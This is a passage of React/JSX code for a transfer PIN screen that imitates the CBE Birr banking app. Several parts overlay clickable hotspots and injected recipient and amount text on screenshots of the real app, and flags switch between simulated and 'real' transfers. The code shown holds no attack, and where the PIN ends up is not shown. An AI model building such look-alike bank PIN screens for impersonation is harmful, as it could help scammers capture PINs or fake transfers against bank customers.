                  <div className="shrink-0 w-full h-[6.8%] min-h-[calc(11*var(--cbe-u))] bg-[#7a1c7d] flex items-center justify-between px-[calc(3.5*var(--cbe-u))] z-30">
                    {/* Back button */}
                    <button
                      type="button"
                      onClick={handleBackFromTransferPin}
                      className="w-[calc(9.5*var(--cbe-u))] h-[calc(9.5*var(--cbe-u))] rounded-[calc(2.6*var(--cbe-u))] border border-white/35 flex items-center justify-center text-white active:bg-white/10 transition-colors cursor-pointer"
                      aria-label="Back"
                    >
                      <ArrowLeft style={{ width: 'calc(5 * var(--cbe-u))', height: 'calc(5 * var(--cbe-u))' }} strokeWidth={2.2} />
                    </button>

                    {/* Title */}
                    <h2
                      style={{ fontSize: 'calc(3.3 * var(--cbe-u))', fontWeight: 600 }}
                      className="text-white tracking-wide truncate px-[calc(2*var(--cbe-u))]"
                    >
                      {transferSource === 'other_wallets' ? 'Wallet Transfer' : 'Bank Transfer'}
                    </h2>

                    {/* Search & Language */}
                    <div className="flex items-center gap-[calc(3*var(--cbe-u))]">
                      <button
                        type="button"
                        className="text-white/90 hover:text-white p-[calc(0.8*var(--cbe-u))] cursor-pointer"
                        aria-label="Search"
                      >
                        <Search style={{ width: 'calc(4.8 * var(--cbe-u))', height: 'calc(4.8 * var(--cbe-u))' }} strokeWidth={2} />
                      </button>
                      <button
                        type="button"
                        onClick={openChangeLanguageScreen}
                        style={{ fontSize: 'calc(2.7 * var(--cbe-u))' }}
                        aria-label="Change Language"
                        title="Change Language / ቋንቋ ይምረጡ"
                        className="text-white font-bold tracking-wider uppercase ml-[calc(0.8*var(--cbe-u))] cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity"
                      >
                        {CBE_UI_TEXT.langBadge[appLang]}
                      </button>
                    </div>
                  </div>

                  {/* MAIN BODY ROUNDED SHEET CONTAINER */}
                  <div className="flex-1 min-h-0 w-full bg-[#D1CFCF] rounded-t-[calc(4.5*var(--cbe-u))] flex flex-col overflow-hidden">
                    {/* 2. AUTHENTICATION SECTION (Upper ~42.5% of body = down to ~46.5% of screen, matching screen_transfer_pin_clean.png) */}
                    <div className="shrink-0 w-full h-[42.5%] bg-[#CCC9CD] px-[calc(6*var(--cbe-u))] pt-[calc(2.8*var(--cbe-u))] pb-[calc(2.8*var(--cbe-u))] flex flex-col items-center justify-start z-20 border-b border-black/10 relative">
                      {/* Top Purple Chevron Down */}
                      <button
                        type="button"
                        onClick={handleBackFromTransferPin}
                        className="p-[calc(1*var(--cbe-u))] text-[#8b278e] hover:opacity-80 active:scale-95 transition-transform cursor-pointer"
                        aria-label="Back to transfer"
                      >
                        <svg style={{ width: 'calc(5 * var(--cbe-u))', height: 'calc(5 * var(--cbe-u))' }} className="fill-current" viewBox="0 0 24 24">
                          <path d="M7.41 8.59L12 13.17l4.59-4.58L18 10l-6 6-6-6 1.41-1.41z"/>
                        </svg>
                      </button>

                      {/* Title & Subtitle */}
                      <div className="mt-[calc(3.5*var(--cbe-u))] flex flex-col items-center text-center">
                        <h3 style={{ fontSize: 'calc(3.1 * var(--cbe-u))', fontWeight: 700 }} className="text-[#1c1b1f] tracking-tight">
                          Authentication
                        </h3>
                        <p style={{ fontSize: 'calc(2.35 * var(--cbe-u))', fontWeight: 400 }} className="text-[#49454f] mt-[calc(0.8*var(--cbe-u))]">
                          Please enter valid PIN to continue the process
                        </p>
                      </div>

                      {/* PIN Input Box */}
                      <div className="w-[82%] bg-[#F7F2FA] rounded-[calc(3*var(--cbe-u))] border border-[#49454f]/70 h-[calc(11.5*var(--cbe-u))] mt-[calc(3.8*var(--cbe-u))] px-[calc(3.5*var(--cbe-u))] flex items-center justify-between shadow-xs">
                        {/* Warning triangle */}
                        <div className="text-[#f59e0b] shrink-0">
                          <svg style={{ width: 'calc(4.8 * var(--cbe-u))', height: 'calc(4.8 * var(--cbe-u))' }} className="fill-current" viewBox="0 0 24 24">
                            <path d="M1 21h22L12 2 1 21zm12-3h-2v-2h2v2zm0-4h-2v-4h2v4z"/>
                          </svg>
                        </div>

                        {/* PIN display */}
                        <div className="flex-1 flex items-center justify-center pointer-events-none select-none">
                          {!transferPin ? (
                            <span style={{ fontSize: 'calc(2.65 * var(--cbe-u))', fontWeight: 400 }} className="text-[#9ca3af]">
                              PIN
                            </span>
                          ) : showTransferPin ? (
                            <span
                              style={{
                                fontSize: transferPin.length > 4 ? 'calc(2.95 * var(--cbe-u))' : 'calc(3.25 * var(--cbe-u))',
                                letterSpacing: transferPin.length > 4 ? 'calc(0.45 * var(--cbe-u))' : 'calc(0.8 * var(--cbe-u))',
                              }}
                              className="text-[#1c1b1f] font-bold"
                            >
                              {transferPin}
                            </span>
                          ) : (
                            <span
                              style={{
                                fontSize: transferPin.length > 4 ? 'calc(3.55 * var(--cbe-u))' : 'calc(4.0 * var(--cbe-u))',
                                letterSpacing: transferPin.length > 4 ? 'calc(0.7 * var(--cbe-u))' : 'calc(1.1 * var(--cbe-u))',
                                paddingTop: 'calc(0.5 * var(--cbe-u))',
                              }}
                              className="text-[#1c1b1f] font-bold"
                            >
                              {'*'.repeat(transferPin.length)}
                            </span>
                          )}
                        </div>

                        {/* Eye toggle */}
                        <button
                          type="button"
                          onClick={() => setShowTransferPin((prev) => !prev)}
                          className="text-[#8b278e] p-[calc(0.8*var(--cbe-u))] hover:opacity-80 active:scale-95 transition-transform cursor-pointer shrink-0"
                          aria-label={showTransferPin ? "Hide PIN" : "Show PIN"}
                        >
                          {showTransferPin ? (
                            <svg style={{ width: 'calc(4.8 * var(--cbe-u))', height: 'calc(4.8 * var(--cbe-u))' }} className="fill-none stroke-current stroke-2" viewBox="0 0 24 24">
                              <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/>
                              <circle cx="12" cy="12" r="3"/>
                            </svg>
                          ) : (
                            <svg style={{ width: 'calc(4.8 * var(--cbe-u))', height: 'calc(4.8 * var(--cbe-u))' }} className="fill-none stroke-current stroke-2" viewBox="0 0 24 24">
                              <path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"/>
                              <line x1="1" y1="1" x2="23" y2="23"/>
                            </svg>
                          )}
                        </button>
                      </div>

                      {/* Incorrect PIN feedback message (sits cleanly inside lower Auth breathing space without shifting cards) */}
                      {transferPinError && (
                        <motion.div
                          initial={{ opacity: 0, y: -4 }}
                          animate={{ opacity: 1, y: 0 }}
                          style={{ fontSize: 'calc(2.7 * var(--cbe-u))' }}
                          className="mt-[calc(2.5*var(--cbe-u))] text-center font-medium text-[#374151]/90 tracking-wide pointer-events-none"
                        >
                          {transferPinError}
                        </motion.div>
                      )}
                    </div>

                    {/* 3. SCROLLABLE CONFIRMATION CARDS (Positioned Lower Right Above Keypad, Smooth Vertical Scroll) */}
                    <div
                      ref={step7ScrollRef}
                      onPointerDown={handleStep7PointerDown}
                      onPointerMove={handleStep7PointerMove}
                      onPointerUp={handleStep7PointerUp}
                      onPointerCancel={handleStep7PointerUp}
                      onPointerLeave={handleStep7PointerUp}
                      className="flex-1 min-h-0 w-full bg-[#D1CFCF] px-[calc(3.8*var(--cbe-u))] overflow-y-auto overflow-x-hidden relative space-y-[calc(2.2*var(--cbe-u))] pt-[calc(2.4*var(--cbe-u))] pb-[calc(2.8*var(--cbe-u))] touch-pan-y [scrollbar-width:thin] [scrollbar-color:#8b278e_transparent] [&::-webkit-scrollbar]:w-1.5 [&::-webkit-scrollbar-thumb]:bg-[#8b278e]/70 [&::-webkit-scrollbar-thumb]:rounded-full [&::-webkit-scrollbar-track]:bg-black/5"
                      style={{
                        WebkitOverflowScrolling: 'touch',
                        overscrollBehaviorY: 'contain',
                        touchAction: 'pan-y',
                      }}
                    >
                      {/* Card 1: Bank / Wallet Name (Bank - MPESA / Awash) */}
                      <div className="w-full min-h-[calc(13.5*var(--cbe-u))] bg-[#F7F2FA] rounded-[calc(3.6*var(--cbe-u))] px-[calc(3.5*var(--cbe-u))] py-[calc(2.2*var(--cbe-u))] flex items-center justify-between shadow-xs border border-white/75 shrink-0">
                        <div className="flex items-center gap-[calc(2.8*var(--cbe-u))] min-w-0">
                          <div className="w-[calc(4.8*var(--cbe-u))] h-[calc(4.8*var(--cbe-u))] rounded-full bg-black text-white flex items-center justify-center shrink-0">
                            <span style={{ fontSize: 'calc(2.3 * var(--cbe-u))' }} className="font-bold italic font-serif">i</span>
                          </div>
                          <div className="flex flex-col min-w-0">
                            <span style={{ fontSize: 'calc(2.25 * var(--cbe-u))', fontWeight: 400 }} className="text-[#4b5563] leading-none">
                              Bank
                            </span>
                            <span style={{ fontSize: 'calc(2.75 * var(--cbe-u))', fontWeight: 500 }} className="text-[#1c1b1f] mt-[calc(0.8*var(--cbe-u))] leading-tight truncate">
                              {transferSource === 'other_wallets'
                                ? (selectedWallet?.name || 'MPESA')
                                : (selectedBank?.name || 'Awash International Bank')}
                            </span>
                          </div>
                        </div>
                        <Check style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} className="text-black shrink-0" strokeWidth={2.5} />
                      </div>

                      {/* Card 2: Customer Name */}
                      <div className="w-full min-h-[calc(13.5*var(--cbe-u))] bg-[#F7F2FA] rounded-[calc(3.6*var(--cbe-u))] px-[calc(3.5*var(--cbe-u))] py-[calc(2.2*var(--cbe-u))] flex items-center justify-between shadow-xs border border-white/75 shrink-0">
                        <div className="flex items-center gap-[calc(2.8*var(--cbe-u))] min-w-0">
                          <div className="w-[calc(4.8*var(--cbe-u))] h-[calc(4.8*var(--cbe-u))] rounded-full bg-black text-white flex items-center justify-center shrink-0">
                            <span style={{ fontSize: 'calc(2.3 * var(--cbe-u))' }} className="font-bold italic font-serif">i</span>
                          </div>
                          <div className="flex flex-col min-w-0">
                            <span style={{ fontSize: 'calc(2.25 * var(--cbe-u))', fontWeight: 400 }} className="text-[#4b5563] leading-none">
                              Customer Name
                            </span>
                            <span style={{ fontSize: 'calc(2.75 * var(--cbe-u))', fontWeight: 500 }} className="text-[#1c1b1f] mt-[calc(0.8*var(--cbe-u))] leading-tight truncate">
                              {transferSource === 'other_wallets'
                                ? (walletReceiverName || '')
                                : (bankReceiverName || '')}
                            </span>
                          </div>
                        </div>
                        <Check style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} className="text-black shrink-0" strokeWidth={2.5} />
                      </div>

                      {/* Card 3: Account No. */}
                      <div className="w-full min-h-[calc(13.5*var(--cbe-u))] bg-[#F7F2FA] rounded-[calc(3.6*var(--cbe-u))] px-[calc(3.5*var(--cbe-u))] py-[calc(2.2*var(--cbe-u))] flex items-center justify-between shadow-xs border border-white/75 shrink-0">
                        <div className="flex items-center gap-[calc(2.8*var(--cbe-u))] min-w-0">
                          <div className="w-[calc(4.8*var(--cbe-u))] h-[calc(4.8*var(--cbe-u))] rounded-full bg-black text-white flex items-center justify-center shrink-0">
                            <span style={{ fontSize: 'calc(2.3 * var(--cbe-u))' }} className="font-bold italic font-serif">i</span>
                          </div>
                          <div className="flex flex-col min-w-0">
                            <span style={{ fontSize: 'calc(2.25 * var(--cbe-u))', fontWeight: 400 }} className="text-[#4b5563] leading-none">
                              Account No.
                            </span>
                            <span style={{ fontSize: 'calc(2.75 * var(--cbe-u))', fontWeight: 500 }} className="text-[#1c1b1f] mt-[calc(0.8*var(--cbe-u))] leading-tight truncate font-sans">
                              {transferSource === 'other_wallets'
                                ? (walletAccountNumber || '0715095670')
                                : (bankAccountNumber || '01320847291000')}
                            </span>
                          </div>
                        </div>
                        <Check style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} className="text-black shrink-0" strokeWidth={2.5} />
                      </div>

                      {/* Card 4: Amount */}
                      <div className="w-full min-h-[calc(13.5*var(--cbe-u))] bg-[#F7F2FA] rounded-[calc(3.6*var(--cbe-u))] px-[calc(3.5*var(--cbe-u))] py-[calc(2.2*var(--cbe-u))] flex items-center justify-between shadow-xs border border-white/75 shrink-0">
                        <div className="flex items-center gap-[calc(2.8*var(--cbe-u))] min-w-0">
                          <div className="w-[calc(4.8*var(--cbe-u))] h-[calc(4.8*var(--cbe-u))] rounded-full bg-black text-white flex items-center justify-center shrink-0">
                            <span style={{ fontSize: 'calc(2.3 * var(--cbe-u))' }} className="font-bold italic font-serif">i</span>
                          </div>
                          <div className="flex flex-col min-w-0">
                            <span style={{ fontSize: 'calc(2.25 * var(--cbe-u))', fontWeight: 400 }} className="text-[#4b5563] leading-none">
                              Amount
                            </span>
                            <span style={{ fontSize: 'calc(2.75 * var(--cbe-u))', fontWeight: 500 }} className="text-[#1c1b1f] mt-[calc(0.8*var(--cbe-u))] leading-tight truncate">
                              {transferSource === 'other_wallets' ? (walletAmount || '1') : (bankAmount || '1')}
                            </span>
                          </div>
                        </div>
                        <Check style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} className="text-black shrink-0" strokeWidth={2.5} />
                      </div>

                      {/* Card 5: Reason (if provided) */}
                      {(transferSource === 'other_wallets' ? walletReason : bankReason) ? (
                        <div className="w-full min-h-[calc(13.5*var(--cbe-u))] bg-[#F7F2FA] rounded-[calc(3.6*var(--cbe-u))] px-[calc(3.5*var(--cbe-u))] py-[calc(2.2*var(--cbe-u))] flex items-center justify-between shadow-xs border border-white/75 shrink-0">
                          <div className="flex items-center gap-[calc(2.8*var(--cbe-u))] min-w-0">
                            <div className="w-[calc(4.8*var(--cbe-u))] h-[calc(4.8*var(--cbe-u))] rounded-full bg-black text-white flex items-center justify-center shrink-0">
                              <span style={{ fontSize: 'calc(2.3 * var(--cbe-u))' }} className="font-bold italic font-serif">i</span>
                            </div>
                            <div className="flex flex-col min-w-0">
                              <span style={{ fontSize: 'calc(2.25 * var(--cbe-u))', fontWeight: 400 }} className="text-[#4b5563] leading-none">
                                Reason
                              </span>
                              <span style={{ fontSize: 'calc(2.75 * var(--cbe-u))', fontWeight: 500 }} className="text-[#1c1b1f] mt-[calc(0.8*var(--cbe-u))] leading-tight truncate">
                                {transferSource === 'other_wallets' ? walletReason : bankReason}
                              </span>
                            </div>
                          </div>
                          <Check style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} className="text-black shrink-0" strokeWidth={2.5} />
                        </div>
                      ) : null}
                    </div>

                    {/* 4. FIXED NUMERIC KEYPAD (Anchored at Bottom ~32.5% of body = ~30.3% of screen) */}
                    <div className="shrink-0 w-full h-[32.5%] bg-[#D1CFCF] px-[calc(2.8*var(--cbe-u))] pb-[calc(2.4*var(--cbe-u))] pt-[calc(2*var(--cbe-u))] border-t border-black/5 z-20">
                      <div className="w-full h-full grid grid-cols-3 grid-rows-4 gap-[calc(2*var(--cbe-u))]">
                        {/* Keys 1-9 */}
                        {['1', '2', '3', '4', '5', '6', '7', '8', '9'].map((digit) => (
                          <button
                            key={digit}
                            type="button"
                            onClick={() => handleTransferKeypadClick(digit)}
                            style={{ fontSize: 'calc(3.55 * var(--cbe-u))' }}
                            className="w-full h-full bg-[#F5F5F5] active:bg-gray-200 text-[#1c1b1f] font-bold rounded-[calc(2.6*var(--cbe-u))] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                          >
                            {digit}
                          </button>
                        ))}

                        {/* Backspace */}
                        <button
                          type="button"
                          onClick={handleTransferBackspace}
                          className="w-full h-full bg-[#F5F5F5] active:bg-gray-200 text-[#1c1b1f] rounded-[calc(2.6*var(--cbe-u))] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                          aria-label="Backspace"
                        >
                          <svg style={{ width: 'calc(4.6 * var(--cbe-u))', height: 'calc(4.6 * var(--cbe-u))' }} className="fill-current" viewBox="0 0 24 24">
                            <path d="M22 3H7c-.69 0-1.23.35-1.59.88L0 12l5.41 8.11c.36.53.9.89 1.59.89h15c1.1 0 2-.9 2-2V5c0-1.1-.9-2-2-2zm-3 12.59L17.59 17 14 13.41 10.41 17 9 15.59 12.59 12 9 8.41 10.41 7 14 10.59 17.59 7 19 8.41 15.41 12 19 15.59z"/>
                          </svg>
                        </button>

                        {/* 0 */}
                        <button
                          type="button"
                          onClick={() => handleTransferKeypadClick('0')}
                          style={{ fontSize: 'calc(3.55 * var(--cbe-u))' }}
                          className="w-full h-full bg-[#F5F5F5] active:bg-gray-200 text-[#1c1b1f] font-bold rounded-[calc(2.6*var(--cbe-u))] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                        >
                          0
                        </button>

                        {/* Next */}
                        <button
                          type="button"
                          onClick={handleProceedToTransferSubmit}
                          disabled={
                            (realBankTransferEnabled && transferSource === 'other_banks')
                              ? (transferPin.length < 4 || transferPin.length > 6)
                              : transferPin.length !== 4
                          }
                          style={{ fontSize: 'calc(3.0 * var(--cbe-u))' }}
                          className={`w-full h-full rounded-[calc(2.6*var(--cbe-u))] flex items-center justify-center font-semibold shadow-xs transition-all ${
                            ((realBankTransferEnabled && transferSource === 'other_banks')
                              ? (transferPin.length >= 4 && transferPin.length <= 6)
                              : transferPin.length === 4)
                              ? 'bg-[#8b278e] text-white active:scale-95 cursor-pointer shadow-md'
                              : 'bg-[#C3B8C7] text-[#86768B] cursor-not-allowed opacity-90'
                          }`}
                        >
                          Next
                        </button>
                      </div>
                    </div>
                  </div>
                </div>
              ) : (
                /* ORIGINAL CLEAN TRANSFER PIN SCREEN FOR CBE SEND MONEY & PHONE NUMBER */
                <div
                  className="w-full h-full overflow-y-auto overflow-x-hidden bg-[#ccc9cd] select-none"
                  style={{ scrollbarWidth: 'none', msOverflowStyle: 'none' }}
                >
                  <div className="min-h-full w-full flex flex-col justify-between">
                    <PngSlice
                      src="/screens/screen_transfer_pin_clean.png"
                      alt="CBEBirr Transfer PIN Authentication Header"
                      naturalWidth={720}
                      naturalHeight={1527}
                      sliceY={0}
                      sliceHeight={468}
                    >
                      {/* Hotspot: Top Bar Back Button (rounded outline) */}
                      <button
                        type="button"
                        onClick={handleBackFromTransferPin}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(1.2, 1527, 0, 468),
                          left: '2.8%',
                          width: '9.5%',
                          height: sliceHeightPct(5.5, 1527, 468),
                        }}
                        aria-label="Back to Transfer Page"
                        className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-20 rounded-xl"
                      />

                      {/* Hotspot: Top Right Language Switcher (EN / አማ) */}
                      <button
                        type="button"
                        onClick={openChangeLanguageScreen}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(1.2, 1527, 0, 468),
                          right: '3.5%',
                          width: '9.0%',
                          height: sliceHeightPct(5.5, 1527, 468),
                        }}
                        aria-label="Change Language"
                        title="Change Language / ቋንቋ ይምረጡ"
                        className={`cursor-pointer border-0 outline-none active:opacity-60 transition-opacity z-20 rounded-lg flex items-center justify-center ${
                          appLang === 'am' ? 'bg-[#8d288e]' : 'bg-transparent'
                        }`}
                      >
                        {appLang === 'am' && (
                          <span
                            style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                            className="text-white leading-none font-sans"
                          >
                            {CBE_UI_TEXT.langBadge[appLang]}
                          </span>
                        )}
                      </button>

                      {/* Hotspot: Top Purple Chevron-Down (Back to originating transfer page) */}
                      <button
                        type="button"
                        onClick={handleBackFromTransferPin}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(6.8, 1527, 0, 468),
                          left: '44.0%',
                          width: '12.0%',
                          height: sliceHeightPct(4.2, 1527, 468),
                        }}
                        aria-label="Back to Transfer Page"
                        className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-full"
                      />

                      {/* Center Input Display (PIN placeholder or stars or numbers) */}
                      <div
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(25.0, 1527, 0, 468),
                          left: '26.0%',
                          width: '48.0%',
                          height: sliceHeightPct(5.2, 1527, 468),
                        }}
                        className="z-20 flex items-center justify-center pointer-events-none select-none"
                      >
                        {!transferPin ? (
                          <span
                            style={{ fontSize: 'calc(2.65 * var(--cbe-u))', fontWeight: 400 }}
                            className="text-[#8e8c8f] tracking-normal"
                          >
                            PIN
                          </span>
                        ) : showTransferPin ? (
                          <span
                            style={{
                              fontSize: transferPin.length > 4 ? 'calc(2.95 * var(--cbe-u))' : 'calc(3.25 * var(--cbe-u))',
                              letterSpacing: transferPin.length > 4 ? 'calc(0.45 * var(--cbe-u))' : 'calc(0.8 * var(--cbe-u))',
                            }}
                            className="text-[#1c1b1f] font-bold"
                          >
                            {transferPin}
                          </span>
                        ) : (
                          <span
                            style={{
                              fontSize: transferPin.length > 4 ? 'calc(3.55 * var(--cbe-u))' : 'calc(4.0 * var(--cbe-u))',
                              letterSpacing: transferPin.length > 4 ? 'calc(0.7 * var(--cbe-u))' : 'calc(1.1 * var(--cbe-u))',
                              paddingTop: 'calc(0.5 * var(--cbe-u))',
                            }}
                            className="text-[#1c1b1f] font-bold"
                          >
                            {'*'.repeat(transferPin.length)}
                          </span>
                        )}
                      </div>

                      {/* Eye Icon Toggle Button (Show/Hide PIN) */}
                      <button
                        type="button"
                        onClick={() => setShowTransferPin((prev) => !prev)}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(25.0, 1527, 0, 468),
                          left: '73.0%',
                          width: '9.0%',
                          height: sliceHeightPct(5.2, 1527, 468),
                        }}
                        aria-label={showTransferPin ? "Hide PIN" : "Show PIN"}
                        className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-20 flex items-center justify-center p-0"
                      />

                      {/* Incorrect PIN feedback message */}
                      {transferPinError && (
                        <motion.div
                          initial={{ opacity: 0, y: -4 }}
                          animate={{ opacity: 1, y: 0 }}
                          exit={{ opacity: 0 }}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(31.5, 1527, 0, 468),
                            left: '12%',
                            width: '76%',
                            fontSize: 'calc(2.7 * var(--cbe-u))',
                          }}
                          className="z-30 text-center font-medium text-[#374151]/90 tracking-wide pointer-events-none"
                        >
                          {transferPinError}
                        </motion.div>
                      )}
                    </PngSlice>

                    <div
                      className="flex-1 min-h-0 w-full"
                      style={{ background: 'linear-gradient(180deg, #ccc9cd 0%, #d1cfcf 100%)' }}
                    />

                    <PngSlice
                      src="/screens/screen_transfer_pin_clean.png"
                      alt="CBEBirr Transfer PIN Keypad"
                      naturalWidth={720}
                      naturalHeight={1527}
                      sliceY={730}
                      sliceHeight={797}
                    >
                      {/* Card 1: Recipient Name & Account Number (Dynamic Injection into white card) */}
                      <div
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(49.1, 1527, 730, 797),
                          left: '15.3%',
                          width: '68.0%',
                          height: sliceHeightPct(8.8, 1527, 797),
                        }}
                        className="z-10 flex flex-col justify-center pointer-events-none select-none"
                      >
                        {transferSource === 'phone_number' ? (
                          phoneReceiverName ? (
                            <>
                              <span
                                style={{ fontSize: 'calc(2.70 * var(--cbe-u))', fontWeight: 400 }}
                                className="text-[#1c1b1f] leading-tight"
                              >
                                Name
                              </span>
                              <span
                                style={{ fontSize: 'calc(2.85 * var(--cbe-u))', fontWeight: 400 }}
                                className="text-[#1c1b1f] leading-tight truncate mt-[calc(0.5*var(--cbe-u))]"
                              >
                                {phoneReceiverName}
                              </span>
                            </>
                          ) : null
                        ) : (
                          <>
                            {displayReceiverName ? (
                              <span
                                style={{ fontSize: 'calc(2.85 * var(--cbe-u))', fontWeight: 400 }}
                                className="text-[#1c1b1f] leading-tight truncate"
                              >
                                {displayReceiverName}
                              </span>
                            ) : null}
                            <span
                              style={{ fontSize: 'calc(2.00 * var(--cbe-u))', fontWeight: 400 }}
                              className="text-[#1c1b1f] font-sans leading-tight mt-[calc(0.8*var(--cbe-u))]"
                            >
                              {receiverAccount || '-'}
                            </span>
                          </>
                        )}
                      </div>

                      {/* Card 2: Amount Label & Value (Dynamic Injection into white card) */}
                      <div
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(57.0, 1527, 730, 797),
                          left: '15.3%',
                          width: '68.0%',
                          height: sliceHeightPct(8.2, 1527, 797),
                        }}
                        className="z-10 flex flex-col justify-center pointer-events-none select-none"
                      >
                        <span
                          style={{ fontSize: 'calc(2.70 * var(--cbe-u))', fontWeight: 400 }}
                          className="text-[#1c1b1f] leading-tight"
                        >
                          Amount
                        </span>
                        <span
                          style={{ fontSize: 'calc(2.00 * var(--cbe-u))', fontWeight: 400 }}
                          className="text-[#1c1b1f] leading-tight mt-[calc(0.5*var(--cbe-u))]"
                        >
                          {transferSource === 'phone_number'
                            ? (phoneSendAmount || '5')
                            : (sendAmount || '5')}
                        </span>
                      </div>

                      {/* 4-ROW IN-APP NUMBER PAD */}
                      {/* Row 1: Keys 1, 2, 3 */}
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('1')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(70.6, 1527, 730, 797),
                          left: '2.8%',
                          width: '29.3%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="1"
                      />
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('2')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(70.6, 1527, 730, 797),
                          left: '35.3%',
                          width: '29.4%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="2"
                      />
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('3')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(70.6, 1527, 730, 797),
                          left: '67.9%',
                          width: '29.3%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="3"
                      />

                      {/* Row 2: Keys 4, 5, 6 */}
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('4')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(78.2, 1527, 730, 797),
                          left: '2.8%',
                          width: '29.3%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="4"
                      />
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('5')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(78.2, 1527, 730, 797),
                          left: '35.3%',
                          width: '29.4%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="5"
                      />
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('6')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(78.2, 1527, 730, 797),
                          left: '67.9%',
                          width: '29.3%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="6"
                      />

                      {/* Row 3: Keys 7, 8, 9 */}
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('7')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(85.8, 1527, 730, 797),
                          left: '2.8%',
                          width: '29.3%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="7"
                      />
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('8')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(85.8, 1527, 730, 797),
                          left: '35.3%',
                          width: '29.4%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="8"
                      />
                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('9')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(85.8, 1527, 730, 797),
                          left: '67.9%',
                          width: '29.3%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="9"
                      />

                      {/* Row 4: Key Backspace (⌫), Key 0, Key Next */}
                      <button
                        type="button"
                        onClick={handleTransferBackspace}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(92.8, 1527, 730, 797),
                          left: '2.8%',
                          width: '29.3%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="Backspace"
                      />

                      <button
                        type="button"
                        onClick={() => handleTransferKeypadClick('0')}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(92.8, 1527, 730, 797),
                          left: '35.3%',
                          width: '29.4%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/10 rounded-xl transition-colors z-20"
                        aria-label="0"
                      />

                      {(((realCbeTransferEnabled && transferSource === 'cbe_account') ||
                        (realPhoneTransferEnabled && transferSource === 'phone_number'))
                        ? transferPin.length >= 4 && transferPin.length <= 6
                        : transferPin.length === 4) && (
                        <div
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(92.8, 1527, 730, 797),
                            left: '67.9%',
